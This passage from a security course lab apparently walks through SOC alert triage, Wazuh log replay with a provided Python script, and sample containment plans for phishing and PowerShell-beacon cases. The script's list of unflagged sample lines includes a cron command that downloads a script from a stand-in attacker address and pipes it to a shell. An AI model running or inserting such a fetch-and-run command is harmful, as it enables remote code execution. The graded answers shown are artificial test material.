    proxy01  median offset -310 s
    ```

    `fromdateiso8601` turns a time into seconds since 1970 and accepts only the exact form `2026-11-05T08:03:50Z` (no `.000`, no offset): if jq says a date doesn't match that format, fix the times your script writes. The filter sorts each source's differences and takes the middle one, the median, so one slow delivery can't drag the result.

    A healthy source's events arrive a few seconds after they happen, so its offset is small and negative. Which source is far outside that? Round its offset to whole minutes: that's how far its clock is behind (negative) or ahead (positive). Add a `fixed` time to your events that corrects it. Because that clock runs behind, some of its raw times can fall before 08:00 even though the collector received those events after 08:00, and on some seeds an alert's own event is one of them: don't drop events by their raw time, and compare times only after the correction.

5. **Triage the queue.** Work each alert in `state/alerts.jsonl` with the playbook above, in priority order ([Alert triage and the SOC workflow](14-04_alert-triage.md) (Lesson 14.4)). Start from the event each alert fired on, for example:

    **Linux**

    ```bash
    # Show spool delivery 56
    jq -c 'select(.seq == 56)' state/spool.jsonl
    ```

    ```text
    {"seq":56,"received":"2026-11-05T09:07:00Z","source":"idp","raw":"2026-11-05T09:06:37Z,jlee,success,198.51.100.84"}
    ```

    Then search your `events.jsonl`, `assets.json` and `changes.json` for what the playbook asks. For every escalation, collect the spool `seq` numbers of the events that prove it. Compare times only after correcting the wrong clock.

6. **Write your answer and check it.** Save `answer.json` in this shape, with your own values, then run `python3 mission14.py check state answer.json`:

    ```text
    {"events": 0, "duplicates": 0,
     "silent_source": "...", "silent_since": "2026-11-05T...Z",
     "skewed_source": "...", "skew_minutes": 0,
     "alerts": {"A-401": {"verdict": "close_btp", "reason": "CHG-..."},
                "A-402": {"verdict": "escalate", "evidence": [12, 34]},
                "A-403": {"verdict": "duplicate", "of": "A-401"},
                "A-404": {"verdict": "close_fp", "reason": "..."}}}
    ```

    Every value in that sample is a placeholder, not seed 8's answer. Give one entry for each alert in your queue (six), keyed by its ID: `escalate` needs `evidence`, a list of spool `seq` numbers; `close_btp` needs a `reason`, which must name the change record when one covers it; `close_fp` takes a short `reason`; `duplicate` needs `of`, the ID of the earlier alert. `check` reports an alert ID that isn't in the queue, and stops with a message if the file isn't valid JSON or repeats a key. Cite only the `seq` numbers that prove an escalation: `check` fails a list longer than 8. `silent_since` is the time of the silent source's last delivery. Keep going until `check` prints `PASS`. Below that line it says that the four answers aren't finished: they're the last part of task 7, and until they hold, `check` ends with exit status 1.

7. **Write the handoff.** One page, `handoff.md`, for Pat, in the style of [Alert triage and the SOC workflow](14-04_alert-triage.md) (Lesson 14.4): every open item with its priority, owner (`pwalsh`, or "Tier 2 on call", since no Tier 2 analyst is named here), state and next action with a time; what you closed and why; and the log-health problems. The silent source and the wrong clock are open items too: name who should fix each, and what the night shift can't see until they do. For each escalation, say what has been preserved and which containment actions are done or still waiting for approval, and whose approval. For the account case, remember from [Analyzing a phishing report](14-05_phishing-analysis.md) (Lesson 14.5) that revoking sessions doesn't end every token at once, so ask Pat to keep watching that account's sign-ins. If an escalation involves Pat's own account or workstation, say so first and give it to Tier 2: nobody investigates their own account (separation of duties, from [Controls and how defenders think](../01_Security_orientation/01-03_security-controls.md) (Lesson 1.3)).

    For every change you closed: has its time run out by 12:00, and do the logs show that the right was removed? If not, it's an open item with an owner. If the right is Pat's own, give the item to Tier 2, for the same reason as above. `state/context/changes.json` has the end time. A removal from a group like this one is event 4729, where the addition was 4728. Search for the group:

    **Linux**

    ```bash
    # Print every delivery that names the group (-r prints plain text)
    jq -r 'select(.raw | contains("Domain Admins")) | "\(.seq) \(.source) \(.raw)"' state/spool.jsonl
    ```

    With seed 8 it printed:

    ```text
    19 dc02 {"TimeCreated": "2026-11-05T08:32:38.000Z", "Computer": "dc02", "EventID": 4728, "TargetUser": "jdoe", "Group": "Domain Admins"}
    26 dc02 {"TimeCreated": "2026-11-05T08:32:38.000Z", "Computer": "dc02", "EventID": 4728, "TargetUser": "jdoe", "Group": "Domain Admins"}
    ```

    Be careful with what a missing line proves. Either domain controller can record the removal, so if one of them is your silent source, the line may only be missing from the spool. In every case the group itself has the answer.

    End the page with a block headed **After you close it**. Disabling an account or isolating a computer limits the attack; it doesn't tell you what the attacker already did or still holds. Answer four questions for every alert you escalated, except "Web traffic before sign-in". That one is an open question about the order of two lines: nothing is shown to be open that somebody could close, so it stays an ordinary open item.

    | Question | What a good answer names |
    | --- | --- |
    | Was it used? | What the attacker did with it, the log that shows it and the `seq` numbers. If you find nothing, the log you searched and up to what time |
    | What was exposed? | Every password, session, computer and set of data the attacker could reach |
    | What must be replaced or ended? | For each account, computer and address: the action, who does it, and the check that proves it worked |
    | What can't be known? | The question, which log is missing or doesn't record it, and who might still have the answer |

    Add one line for each case: another explanation that fits the same lines, and what would decide between the two.

    Give the actions in this order: save the evidence; disable the account or reset its password; end its sessions and tokens; close other ways in, such as a sign-in factor, a mail rule, an account or a group membership the attacker added; then search the logs for past use. One exception: if the attacker may still control a computer, or another device such as a printer, isolate it first, before any copying, and leave it switched on. That holds even if its calls have stopped. For the first and last step, search the whole spool for each address and name in your escalations, not only the events the alerts fired on. Start with the attacker's side. With seed 8:

    **Linux**

    ```bash
    # For each name and address from the escalations (use your own), print every delivery that mentions it
    for x in mfa-renew.example 198.51.100.84 198.51.100.173; do echo "== $x"; jq -r --arg x "$x" 'select(.raw | contains($x)) | "\(.seq) \(.source) \(.raw)"' state/spool.jsonl; done
    ```

    ```text
    == mfa-renew.example
    29 proxy01 2026-11-05 08:35:37 user=jlee method=GET host=portal.lab.test.mfa-renew.example status=200
    32 proxy01 2026-11-05 08:36:00 user=jlee method=POST host=portal.lab.test.mfa-renew.example status=302
    == 198.51.100.84
    56 idp 2026-11-05T09:06:37Z,jlee,success,198.51.100.84
    == 198.51.100.173
    67 fw01 <134>Nov  5 09:25:02 fw01 nft: action=allow src=10.20.30.3 dst=198.51.100.173 dport=443
    71 fw01 <134>Nov  5 09:30:01 fw01 nft: action=allow src=10.20.30.3 dst=198.51.100.173 dport=443
    75 fw01 <134>Nov  5 09:34:59 fw01 nft: action=allow src=10.20.30.3 dst=198.51.100.173 dport=443
    79 fw01 <134>Nov  5 09:40:00 fw01 nft: action=allow src=10.20.30.3 dst=198.51.100.173 dport=443
    81 fw01 <134>Nov  5 09:45:01 fw01 nft: action=allow src=10.20.30.3 dst=198.51.100.173 dport=443
    86 fw01 <134>Nov  5 09:49:59 fw01 nft: action=allow src=10.20.30.3 dst=198.51.100.173 dport=443
    ```

    `contains($x)` keeps a delivery when its raw line holds the text anywhere. Here it shows that no second person opened the fake page and no second computer talked to the outside address, as far as these six sources reach. A repeated delivery of the same event would show up twice.

    Then run it again with the two accounts and the addresses of their workstations, from `state/context/assets.json`. That list is longer and mostly ordinary work, and it's where you find what happened *after* the alert. Read each match: a search for `10.20.30.3` also finds `10.20.30.32`.

    **Write the four answers a second time, as codes.** The handoff tells Pat; `after.json` is the part a program can check. Save it beside `answer.json`, with one entry for each alert that needs the four answers. Every value here is a placeholder:

    ```text
    {"A-401": {"used": {"answer": "yes", "shown_by": [12, 34]},
               "exposed": ["...", "..."],
               "replace": ["...", "...", "..."],
               "not_known": [{"question": "A whole question, in your words?", "ask": "..."}]}}
    ```

    `used`: the answer is `yes`, `no` or `not-known`. "Used" means something else for each rule:

    | Rule | It was used if |
    | --- | --- |
    | Sign-in from new location | somebody signed in with what was typed on the fake page |
    | Office app started PowerShell | the command ran and the computer called out after it |
    | Admin group membership changed | somebody did something with the new right. A sign-in line shows that the account was active, not what it did |
    | Port scan from inside | at least one of the connections in the alert got through |

    For `yes` and `no`, `shown_by` lists 1 to 8 `seq` numbers, as numbers, that together show it. For `no`, name every connection in the alert, each once: one refused connection says nothing about the others. `not-known` is an honest answer when no source you have would show it. Then `shown_by` names the log that would, with a code from the `ask` table below.

    `exposed`: every code that the case supports, and no other.

    | Code | What it stands for |
    | --- | --- |
    | `password` | The account's password |
    | `sessions` | The account's open sessions and tokens, and a sign-in code typed on a fake page |
    | `account-data` | Everything the account can open: mail, files, shares, portal |
    | `device` | Everything on a computer or device that may be under somebody else's control: files, settings, saved passwords |
    | `neighbors` | Computers that such a device can reach without passing fw01 |
    | `targets` | Northstar's computers that a connection from such a device reached. A connection that fw01 dropped reached nothing |
    | `domain` | Every account and computer a Domain Admin can control |

    `replace`: the actions, in the fixed order above, even where two teams work at the same time. Actions of the same step may stand in any order. `remove-membership`, `check-additions`, `change-reused`, `other-accounts`, `remove-mail`, `block-page` and `block-address` all belong to the step "close other ways in". In real life another team may block an address earlier; here, write it in that step. Rebuilding belongs to the last step, before or after the search.

    Until somebody explains an escalation, treat its account or device as if an attacker holds it. List an action that looks for something even when you can't tell yet whether it will find anything.

    | Code | Action |
    | --- | --- |
    | `save-lines` | Copy the log lines the case rests on to a place of their own |
    | `isolate` | Cut the computer or device off the network and leave it on |
    | `switch-off` | Turn the computer or device off |
    | `copy-device` | Copy its memory, then its disk; from a printer, its logs and settings |
    | `reset-account` | Disable the account, or reset its password from another computer |
    | `delete-account` | Delete the account |
    | `end-sessions` | End all of the account's sessions and tokens |
    | `remove-membership` | Take the account out of the group |
    | `check-additions` | Look for what was added and nobody recognizes, and remove it: a sign-in factor, a mail rule, an application, an account |
    | `change-reused` | Change a password typed on a fake page everywhere else its owner used it |
    | `other-accounts` | Do the same for every other account that signed in on the computer |
    | `remove-mail` | Find the mail that started it and remove it from every mailbox |
    | `block-page` | Block the fake page at the proxy |
    | `block-address` | Block the outside address |
    | `search-logs` | Search every log you can get for the names and addresses of the case, before and after the alert |
    | `rebuild` | Rebuild the computer or device before it goes back |

    `not_known`: at least one question for each case, and who or what might answer it. If the source that went silent is one your case's own evidence comes from, the time after it stopped is a question of its own.

    | Code | Who or what might answer |
    | --- | --- |
    | `app-logs` | The mail, file and portal logs, which the spool doesn't hold |
    | `dc-log` | The Security logs on the domain controllers themselves. The spool holds two kinds of their events, without who made a change |
    | `device` | The computer's or device's own logs, memory and disk |
    | `owner` | The person the account belongs to |
    | `change-owner` | The person who approved the change record |
    | `silent-source` | The silent source itself, once it sends again: what it kept in the meantime |
    | `fw01`, `proxy01`, `idp`, `edr`, `dc01`, `dc02` | The source's lines in the spool, once more |

    Then run the same `check` as in task 6. Each `FAIL after:` line names the case and the question, and what kind of thing is wrong. Keep going until the last line says that the triage holds and the four answers hold. `check` can't judge your question's wording, the handoff, who does each action or the check that proves it: read those yourself.

    **If your queue has only two such alerts**, the sign-in and the PowerShell one, also make seed 3 in a second folder and write down the four answers for its admin and printer alerts. They come out differently:

    **Linux**

    ```bash
    # Make a second practice shift, seed 3, beside your own
    python3 mission14.py make --seed 3 --out state3
    ```

    ```text
    wrote state3: 176 deliveries from 6 sources, 6 alerts
    ```

    To check them, save the two entries as `state3/after.json` and a file that holds only `{}` as `state3/answer.json`, and run `python3 mission14.py check state3 state3/answer.json`. Ignore the lines about the triage and about the alerts you left out. Your two answers hold when no `FAIL after:` line names either alert.

8. **Automate one step.** Pick one action from today's escalations that [Automation and SOAR](14-06_soar.md) (Lesson 14.6)'s guardrails would let a playbook take automatically, and one that should stay behind an approval gate. Write two sentences on each.

9. **Ask the live SIEM.** Tasks 1 to 8 gave you a queue somebody else's SIEM produced. This task has you produce one: you replay a second seeded log through your own Wazuh server from [SIEM, EDR, NDR and XDR](14-03_siem-and-edr.md) (Lesson 14.3) and answer two questions that the log file alone can't answer, because the answers are decisions Wazuh's rules make. It needs the lab you built in Try it Parts 6 and 7 of [SIEM, EDR, NDR and XDR](14-03_siem-and-edr.md) (Lesson 14.3): the Wazuh VM running, the `nslab-wsl` agent Active, and the agent following `/opt/nslab/replay.log`. **File to use** without that lab: a real server's alerts for a log like this one; "If your computer can't run a VM" at the end has the steps. Save the script below as `live14.py` in `~/mission-14`, read it, and generate the log with the same seed as the rest of your Mission:

    **Linux**

    ```bash
    # Generate the live log extract for your seed
    python3 live14.py make --seed "$SEED" --out state/live
    ```

    ```text
    wrote state/live/bastion.log: 16 lines
    ```

    `bastion.log` is a made-up extract from a Linux host, `bastion01`, in ordinary syslog format. Read it before you replay it and decide which line worries you most. Then append it to the file your agent follows, give Wazuh a minute, and copy the server's alerts to your terminal as you did in [SIEM, EDR, NDR and XDR](14-03_siem-and-edr.md) (Lesson 14.3) (put your Wazuh VM's address in place of 192.168.56.106):

    **Linux**

    ```bash
    # Append it to the file your Wazuh agent follows
    cat state/live/bastion.log >> /opt/nslab/replay.log
    # Give Wazuh a minute
    sleep 60
    # Copy the server's alerts file here
    ssh wazuh-user@192.168.56.106 "sudo cat /var/ossec/logs/alerts/alerts.json" > alerts.json
    ```

    In the dashboard, the search `predecoder.hostname:bastion01` in Threat Hunting > Events shows what Wazuh made of your file. Work there first: sort by level, open the highest alert, and read which lines it counted. Then answer two questions.

    **Which alert is the highest, and what does it blame?** Give its rule ID, its level and the source address in it. This prints your file's alerts as count, level, rule ID and source address:

    **Linux**

    ```bash
    # Count your file's alerts by level, rule and source address (grep -Ff keeps only lines that appear in your file)
    jq -r 'select(.predecoder.hostname == "bastion01") | "\(.rule.level) \(.rule.id) \(.data.srcip // "-")\t\(.full_log)"' alerts.json | grep -Ff state/live/bastion.log | cut -f1 | sort | uniq -c | sort -k2,2nr
    ```

    Seed 8 printed this on the course's server (Wazuh 4.14.5, November 14, 2026; the sshd, syslog and PAM rule files are the same in 4.14.10):

    ```text
          1 10 5712 198.51.100.246
          1 8 5104 -
          1 8 5758 198.51.100.246
          2 5 5760 192.0.2.143
          8 5 5710 198.51.100.246
          1 3 5715 192.0.2.143
    ```

    **Which lines raised no alert at all?** A SIEM's silence is a decision too. This lists every line of your file that isn't the `full_log` of any alert, with its line number:

    **Linux**

    ```bash
    # Save the distinct log lines Wazuh alerted on
    jq -r 'select(.predecoder.hostname == "bastion01") | .full_log' alerts.json | sort -u > alerted.txt
    # List, with line numbers, the lines of your file that raised no alert (-v not matching, -x whole line, -F fixed text, -f patterns from file)
    grep -n -vxFf alerted.txt state/live/bastion.log
    ```

    Seed 8 printed:

    ```text
    13:Nov  5 09:35:35 bastion01 systemd[1]: auditd.service: Deactivated successfully.
    16:Nov  5 09:52:36 bastion01 sshd[7342]: fatal: Unable to negotiate with 198.51.100.246 port 54400: no matching key exchange method found. Their offer: diffie-hellman-group1-sha1 [preauth]
    ```

    Add a `live` object to your `answer.json`, beside the keys from task 6, and check it:

    ```text
    "live": {"top_rule": "0", "top_level": 0, "top_srcip": "...", "no_alert_lines": [0, 0]}
    ```

    **Linux**

    ```bash
    # Check your live answers
    python3 live14.py check state/live answer.json
    ```

    `mission14.py check` ignores the `live` object, and `live14.py check` reads nothing else, so run both. Then write two or three sentences in your handoff: which silent line would you least want Northstar's SIEM to stay silent about, and what rule would you write for it? Here is the script. Save it exactly as `live14.py`:

    ```python
    #!/usr/bin/env python3
    """Mission 14, task 9: two answers that only your running Wazuh can give (teaching scenario).

      live14.py make --seed N --out DIR      write DIR/bastion.log, a seeded log extract
      live14.py check DIR ANSWER.json        grade the "live" part of your answer

    DIR/bastion.log is a made-up extract from the Linux host bastion01 on 2026-11-05: sshd,
    PAM, cron and kernel lines in the ordinary syslog format. You replay it through your Wazuh
    agent (Lesson 14.3, Try it Part 7) and read the result in the SIEM. Addresses come from the
    documentation ranges 198.51.100.0/24 and 192.0.2.0/24. Standard library only. Nothing here
    touches a real system."""
    import argparse, json, os, random, sys
    from datetime import datetime, timedelta

    START = datetime(2026, 11, 5, 9, 0, 0)
    STAFF = ['jlee', 'pwalsh', 'dana', 'jdoe', 'mpatel', 'tgray', 'rkhan', 'lnovak']
    GUESSES = ['admin', 'oracle', 'test', 'ubuntu', 'postgres', 'git', 'deploy', 'ftpuser',
               'guest', 'backup', 'nagios', 'pi', 'support', 'jenkins', 'www', 'demo']
    # Single lines Wazuh 4.14 raises an alert for (checked with wazuh-logtest on 4.14.5).
    LOUD = [
        'sshd[{pid}]: error: maximum authentication attempts exceeded for root from {bad} port {port} ssh2 [preauth]',
        'sshd[{pid}]: Did not receive identification string from {bad} port {port}',
        'kernel: device eth0 entered promiscuous mode',
        'useradd[{pid}]: new user: name=svc-backup, UID=1002, GID=1002, home=/home/svc-backup, shell=/bin/bash, from=/dev/pts/0',
        'passwd[{pid}]: pam_unix(passwd:chauthtok): password changed for root',
        'su[{pid}]: pam_unix(su:auth): authentication failure; logname={user} uid=1001 euid=0 tty=/dev/pts/0 ruser={user} rhost=  user=root',
        'sshd[{pid}]: reverse mapping checking getaddrinfo for host.example [{bad}] failed - POSSIBLE BREAK-IN ATTEMPT!',
    ]
    # Single lines Wazuh 4.14 raises NO alert for: no rule matches, or the rule's level is under 3.
    QUIET = [
        'CRON[{pid}]: (root) CMD (curl -s http://{bad}/x.sh | sh)',
        'sshd[{pid}]: fatal: Unable to negotiate with {bad} port {port}: no matching key exchange method found. Their offer: diffie-hellman-group1-sha1 [preauth]',
        'sshd[{pid}]: Received disconnect from {bad} port {port}:11: Bye Bye [preauth]',
        'systemd[1]: auditd.service: Deactivated successfully.',
    ]

    def build(seed):
        rng = random.Random(seed * 104729 + 14)
        bad = '198.51.100.%d' % rng.randint(10, 250)
        home = '192.0.2.%d' % rng.randint(10, 250)
        user = rng.choice(STAFF)
        events = []                                     # (seconds after START, text, kind)
        def add(sec, text, kind):
            pid, port = rng.randint(2000, 9999), rng.randint(32768, 60999)
            events.append((sec, text.format(pid=pid, port=port, bad=bad, user=user), kind))
        t = rng.randint(60, 600)
        for name in rng.sample(GUESSES, rng.randint(9, 14)):        # the guessing run, one address
            add(t, 'sshd[{pid}]: Failed password for invalid user %s from {bad} port {port} ssh2' % name, 'guess')
            t += rng.randint(1, 3)
        t = rng.randint(700, 1500)
        for _ in range(rng.randint(2, 5)):                          # a staff member mistypes, then gets in
            add(t, 'sshd[{pid}]: Failed password for {user} from %s port {port} ssh2' % home, 'typo')
            t += rng.randint(3, 9)
        add(t, 'sshd[{pid}]: Accepted password for {user} from %s port {port} ssh2' % home, 'login')
        for text in rng.sample(LOUD, 2):
            add(rng.randint(1600, 3400), text, 'loud')
        for text in rng.sample(QUIET, rng.randint(2, 3)):
            add(rng.randint(1600, 3400), text, 'quiet')
        events.sort(key=lambda e: e[0])                 # sorted() is stable: equal times keep their order
        lines = ['%s bastion01 %s' % ((START + timedelta(seconds=s)).strftime('%b %e %H:%M:%S'), text)
                 for s, text, _ in events]
        quiet = [n for n, e in enumerate(events, 1) if e[2] == 'quiet']
        return {'lines': lines, 'bad': bad, 'quiet': quiet}

    def make(seed, out):
        w = build(seed)
        os.makedirs(out, exist_ok=True)
        with open(os.path.join(out, 'bastion.log'), 'w') as f:
            f.write('\n'.join(w['lines']) + '\n')
        with open(os.path.join(out, 'live.json'), 'w') as f:
            json.dump({'seed': seed}, f)
        print('wrote %s: %d lines' % (os.path.join(out, 'bastion.log'), len(w['lines'])))

    def check(state, answer_file):
        try:
            seed = json.load(open(os.path.join(state, 'live.json')))['seed']
            ans = json.load(open(answer_file))
        except (OSError, ValueError, KeyError, TypeError) as err:
            sys.exit('check: cannot read the state folder or the answer file (%s)' % err)
        live = ans.get('live') if isinstance(ans, dict) else None
        if not isinstance(live, dict):
            sys.exit('check: the answer file needs a "live" object, as task 9 shows')
        w = build(seed)
        problems = []
        def need(ok, text):
            if not ok:
                problems.append(text)
        need(str(live.get('top_rule')) == '5712', 'top_rule: %s is not the rule ID of the highest-level alert' % live.get('top_rule'))
        need(live.get('top_level') == 10, 'top_level: %s is not that alert\'s level' % live.get('top_level'))
        need(live.get('top_srcip') == w['bad'], 'top_srcip: %s is not the source address in that alert' % live.get('top_srcip'))
        got = live.get('no_alert_lines')
        need(isinstance(got, list) and all(type(n) is int for n in got) and sorted(got) == w['quiet'],
             'no_alert_lines: %s is not the list of bastion.log line numbers that raised no alert' % got)
        for p in problems:
            print('FAIL ' + p)
        print('PASS' if not problems else 'problems found: %d' % len(problems))
        return not problems

    if __name__ == '__main__':
        p = argparse.ArgumentParser(description='Mission 14 task 9: the live SIEM part')
        sub = p.add_subparsers(dest='cmd', required=True)
        m = sub.add_parser('make')
        m.add_argument('--seed', type=int, required=True)
        m.add_argument('--out', required=True)
        c = sub.add_parser('check')
        c.add_argument('state')
        c.add_argument('answer')
        args = p.parse_args()
        if args.cmd == 'make':
            make(args.seed, args.out)
        else:
            sys.exit(0 if check(args.state, args.answer) else 1)
    ```

## What to hand in

- `normalize.py` and `events.jsonl`.
- Your seed, `answer.json`, and the output of `python3 mission14.py check state answer.json` showing `PASS`. Use a seed other than 8: seed 8's counts, times and offsets are printed in this Mission.
- `handoff.md`, written for Pat: she's taking over the risk, so lead with what she has to act on and when.
- Your two automation choices from task 8.
- From task 9: the output of `python3 live14.py check state/live answer.json` showing `PASS`, and your sentences on the silent line. From [SIEM, EDR, NDR and XDR](14-03_siem-and-edr.md) (Lesson 14.3): `queries.txt`, your rule groups from `local_rules.xml` and your three tuning lines. These are the part of your hand-in that shows you have operated a SIEM, not only read one's output. Without the Wazuh VM, hand in the list under "What you hand in without the VM" at the end of this page; it shows that you can read a SIEM's output, not that you have operated one.
- One paragraph on the trap that nearly caught you, or that you think would catch most analysts, and how you spotted it.
- `after.json`, and the last three lines of the same `check` run, ending in `Result: the triage holds, the four answers hold`. If you also worked seed 3, add `state3/after.json`.

`handoff.md` must end with its **After you close it** block: the four answers in words, with who does each action and the check that proves it. Below the block, put your four scores from "Check your work" with one reason each. Without `after.json` the Mission isn't finished, even if `check` prints `PASS` for the triage.

If you finished this Mission before `after.json` was part of it, your `answer.json` still holds: it gets the same verdict as before. Save the new `mission14.py` over the old one, write only `after.json`, and run `check` again.

**Portfolio record.** The folder this step makes is optional for the module and needed for your portfolio.

Before you export or commit anything, check that every file is your own work on fake or lab data and holds no real name, address, credential or key. Do not publish lab kit code you did not write, sample binaries or anything that could work as attack tooling; publish the report and the detections instead.

The app writes it for you: on the Portfolio page, open this Mission's write-up and fill in what is missing. The app copies your hand-in boxes into Evidence: read that text before you export. Click **Mark ready**, then open **Check and export** and follow [Publish your portfolio with GitHub Desktop](../../Reference_Library/09_Publish_your_portfolio_on_GitHub.md). In Edge or Chrome the export writes into a folder you pick; in other browsers, download each file on that page. It makes the folder `module-14` with a `README.md` and the folders `files` and `screenshots`, and a `NOTES.md` if you filled in its lines. **Add files** on the write-up copies your scripts, notes and screenshots into them.

**The other way, with Git.** Copy your hand-in files to a folder named `module-14` in your portfolio repository (a repository of your own work, private at first, described in *Building a portfolio*). Add a `README.md` with five sections: What it is, Reproduce, Evidence, Skills shown, What it does not show. Add a `NOTES.md` of five lines or fewer: what you did, one thing that went wrong, what you would check next. Commit and push it, as [Git fundamentals](../08_Scripting_automation_and_version_control/08-07_git.md) (Lesson 8.7) taught. Read it on GitHub as a stranger would before you make the repository public.

## Check your work

A passing `check` is necessary but not sufficient: it grades the facts, the verdicts and the codes in `after.json`, not your handoff. These are the shortcuts that fail, all real runs with seed 8 (your seed's details will differ). In the runs about `answer.json`, the right `after.json` lay beside it.

**Counting deliveries instead of events** (`"events": 153, "duplicates": 0`):

```text
FAIL events: 153 is not the number of unique events
FAIL duplicates: 0 is not the number of repeated deliveries
problems found: 2
After you close it: the four answers hold for 2 cases
Result: the triage is not finished, the four answers hold
```

**Trusting the proxy's clock and working the duplicate alert twice.** Escalating "Web traffic before sign-in" because the raw times say so, and closing the second admin-group alert with the change record as if it were a separate event:

```text
FAIL A-402: verdict escalate is wrong
FAIL A-403: verdict close_btp is wrong
FAIL A-403: name the alert it duplicates
problems found: 3
After you close it: the four answers hold for 2 cases
Result: the triage is not finished, the four answers hold
```

**Escalating without evidence.** Citing only the event each alert fired on is a forward, not an escalation:

```text
FAIL A-405: evidence must cite the credential POST and the sign-in
FAIL A-406: evidence must cite the PowerShell event and a beacon connection
problems found: 2
After you close it: the four answers hold for 2 cases
Result: the triage is not finished, the four answers hold
```

**Missing the silent source**, because no alert mentioned it:

```text
FAIL silent_source: None is not the source that went quiet
FAIL silent_since: give the time of its last delivery, as YYYY-MM-DDTHH:MM:SSZ
problems found: 2
After you close it: the four answers hold for 2 cases
Result: the triage is not finished, the four answers hold
```

**Stopping at the verdicts**, with no `after.json`:

```text
PASS
FAIL after: after.json is missing: the four answers of "After you close it" are not there yet
After you close it: not finished
Result: the triage holds, the four answers are not finished
```

**A wrong order.** In the account case the sessions end before the password is reset, so whoever holds the password signs in again. In the workstation case the copies come before the isolation:

```text
PASS
FAIL after: A-405, replace: the order lets the attacker back in or loses evidence
FAIL after: A-406, replace: the order lets the attacker back in or loses evidence
After you close it: not finished
Result: the triage holds, the four answers are not finished
```

**Reading the live SIEM's loudest rule instead of its highest** (answering task 9 with the rule that fired most often, and no silent lines):

```text
FAIL top_rule: 5710 is not the rule ID of the highest-level alert
FAIL top_level: 5 is not that alert's level
FAIL no_alert_lines: [] is not the list of bastion.log line numbers that raised no alert
problems found: 3
```

`check` exits with status 1 whenever anything fails. When your own answer passes, read your handoff as `pwalsh` would at 12:01. Does she know which attack is live, whose account and which host are involved, what's already been done, what she must do first and by when, and what she can't see? If she'd have to call you, the handoff isn't finished.

**After you close it, for seed 8.** Compare yours with this one after you've written it. The proxy times are corrected by five minutes. The shift is a practice case of its own: some names in it, and with some seeds the fake page's domain, also appear in Module 16, but its events aren't part of the break-in that module investigates.

**A-405, Jordan's account (`jlee`)**

*Was it used?* Yes. A form was posted to `portal.lab.test.mfa-renew.example` at 08:41:00 (`seq` 32), and the account signed in from 198.51.100.84 at 09:06:37 (`seq` 56). Nobody else opened the page, and that address appears nowhere else in the spool up to 12:00.

*What was exposed?* Jordan's password, any sign-in code typed on the fake page, any session captured there, and everything the account can open. For a SOC analyst that can include the alert queue, the log searches and the case notes.

*What must be replaced or ended?*

| Action, in order | Who | Check |
| --- | --- | --- |
| Copy the sign-in, proxy and domain controller lines | Night shift, done before 12:00 | The copies open and hold every `seq` named here |
| Disable the account, or reset its password on a call to a number already on file | Identity team | The old password is refused |
| End all sessions and tokens | Identity team | An old session is refused; Pat watches the account's sign-ins and its mail, file and portal activity, from any address, until the longest token has expired |
| Remove any sign-in factor, mail rule or application Jordan doesn't recognize | Identity team, with Jordan on the phone | The list that's left, read aloud to Jordan |
| Change the password anywhere else Jordan used it | Jordan | Jordan confirms each place |
| Block the fake page at the proxy | Network team | A test request for the page is refused |
| Block 198.51.100.84 at the sign-in service and the firewall | Identity and network teams | The rule is in place, and no accepted sign-in from it follows |
| Search the logs from before the shift and after it for the page, the address and the account | Tier 2 | The searches, and the time each one reached, are in the ticket |
| Go through the lines named below with Jordan | Tier 2 | Jordan has said of each line whether it was them; if one on ws07 wasn't, isolate ws07 |

*What can't be known?* What was read or changed with the account: the spool has no mail, file or portal log, so Tier 2 asks for those from 08:41 on, when the form was posted. Which later lines for `jlee` are Jordan's own work and which the attacker's: Jordan was at work, so activity is normal. The sign-ins from ws07 at 08:50:00, 08:57:40 and 11:09:54 (`seq` 35, 42 and 119) fit that. The browsing after 09:06 (`seq` 113, 140 and 148) names the account but no computer, and the domain controller lines (`seq` 80, 87, 90, 101 and 147) name no address, so they don't settle it. Jordan can answer part of this.

*Another explanation?* Jordan could have typed the password into the fake page and, 25 minutes later, signed in from another network themselves, over a phone for example. That fits both lines. A call to Jordan, on a number already on file, settles who signed in. The password counts as stolen either way.

**A-406, Dana's workstation ws03 (`dana`)**

*Was it used?* Yes. Outlook started an encoded PowerShell command at 09:22:59 (`seq` 65), and ws03 then called 198.51.100.173 six times, five minutes apart, from 09:25:02 to 09:49:59 (`seq` 67 to 86). No other computer called that address. Dana's account was active after that too, on ws03 (`seq` 107) and in lines that name no address (`seq` 76, 84, 94, 96, 109, 134 and 146). ws03 itself still connected out at 10:04:14 (`seq` 92), so nothing had isolated it by then.

*What was exposed?* Everything on ws03 and everything Dana was signed in to there: the account's password, open sessions, saved passwords, local files, and the shares the account can reach.

*What must be replaced or ended?* For a computer the attacker may still control, even if its calls have stopped, isolation comes first and the slow copies second: an isolated computer that stays on can still be copied. The teams work at the same time, so the password reset, the sessions and the address block don't wait for the disk copy.

| Action, in order | Who | Check |
| --- | --- | --- |
| Isolate ws03 and leave it on. EDR has been silent since 09:54:20, so if its console can't confirm the isolation, cut its switch port. A block on fw01 is second best, because it doesn't stop ws03 from reaching its neighbors | Tier 2, with the network team | No `action=allow` line from 10.20.30.3 follows, except to the EDR service |
| Copy the EDR and firewall lines | Night shift, done before 12:00 | The copies open and hold every `seq` named here |
| Copy its memory, then its disk | Tier 2 | The checksums of the copies are recorded and match |
| Reset Dana's password from another computer | Identity team | The old password is refused |
| End all of Dana's sessions and tokens | Identity team | An old session is refused; the account's activity is watched until the longest token has expired |
| Remove any sign-in factor, mail rule or application Dana doesn't recognize | Identity team, with Dana on the phone | The list that's left, read aloud to Dana |
| Do the same for every other account that signed in on ws03 | Tier 2 lists them from ws03's own log; identity team | Each name on the list has a date and a result |
| Find the mail that started it and remove it from every mailbox | Mail administrator | A new search for it finds nothing |
| Block 198.51.100.173 | Network team | A test connection shows up as `action=drop`, and no new `action=allow` line for it follows |
| Search the logs from before the shift and after it for the address, ws03 and `dana` | Tier 2 | The searches, and the time each one reached, are in the ticket |
| Rebuild ws03 before it goes back | Endpoint team | EDR reports from it again, and it's quiet for a day |

*What can't be known?* What the command did: the alert holds only its first characters, which decode to `$s=`. How much data left: the firewall records that a connection was allowed, not its size. What ran on ws03 after 09:54:20, when EDR stopped sending. The calls stopped before that, and the logs don't say why. Whether the later lines for `dana` are Dana's own work or the attacker's. The computer's own logs and memory, and Dana, may answer some of these. EDR may have kept what it didn't send.

*Another explanation?* A tool of Northstar's own could start PowerShell from Outlook. Then the IT team would know it, and it would have a reason to call one outside address every five minutes. The full command, from ws03's own logs or memory, settles it. Until then ws03 counts as controlled by somebody else.

**The same answers as `after.json`.** This file passes for seed 8:

```text
